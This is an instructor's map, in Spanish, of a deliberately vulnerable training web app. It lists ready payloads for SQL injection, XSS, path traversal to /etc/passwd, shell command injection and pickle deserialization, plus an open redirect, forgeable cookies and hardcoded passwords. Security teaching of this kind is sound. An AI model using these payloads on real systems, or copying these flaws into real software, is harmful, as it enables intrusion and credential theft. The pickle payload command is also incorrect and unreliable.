# vulnapp.py — mapa de vulnerabilidades (solo para el instructor)

Correr: `python3 vulnapp.py` → http://localhost:8000
Uso académico, red aislada (localhost). No desplegar en red pública.

| Ruta | Vulnerabilidad | Payload de ejemplo |
|---|---|---|
| `POST /login` | SQLi — bypass de autenticación | usuario: `admin' OR '1'='1' --` , password: cualquier cosa |
| `GET /search?q=` | SQLi UNION-based + XSS reflejado | `q=' UNION SELECT username,password,role FROM users--` ; `q=<script>alert(1)</script>` |
| `GET /profile?id=` | SQLi en parámetro numérico, IDOR | `id=1 OR 1=1` ; `id=2` (ver perfil de otro usuario sin sesión) |
| `POST /comments` | XSS almacenado | author: `<img src=x onerror=alert(1)>` |
| `GET /file?name=` | Path traversal / LFI | `name=../../../../etc/passwd` |
| `GET /ping?host=` | Command injection (shell=True) | `host=127.0.0.1; cat /etc/passwd` o `` host=`whoami` `` |
| `POST /export` | Deserialización insegura (pickle) → RCE | generar payload: `python3 -c "import pickle,base64,os; print(base64.b64encode(pickle.dumps(os.system('id'))))"` y mandarlo en `data=` |
| `GET /go?url=` | Open redirect | `url=https://evil.example` |
| `POST /login` cookie | Sesión sin firmar, manipulable | editar cookie `session=admin:admin` manualmente |
| Credenciales | Credenciales débiles hardcodeadas | admin / S3cr3tAdm1n!, ana / ana123, luis / luis123 |
| Todas | CSRF — sin tokens en formularios | cualquier POST desde un HTML externo funciona |

Diseño: un solo archivo, `http.server` + `sqlite3` de la librería estándar, sin frameworks.
Base de datos y archivo de ejemplo se regeneran en cada arranque (`/tmp/vulnapp.db`, `/tmp/labfiles/notas.txt`).
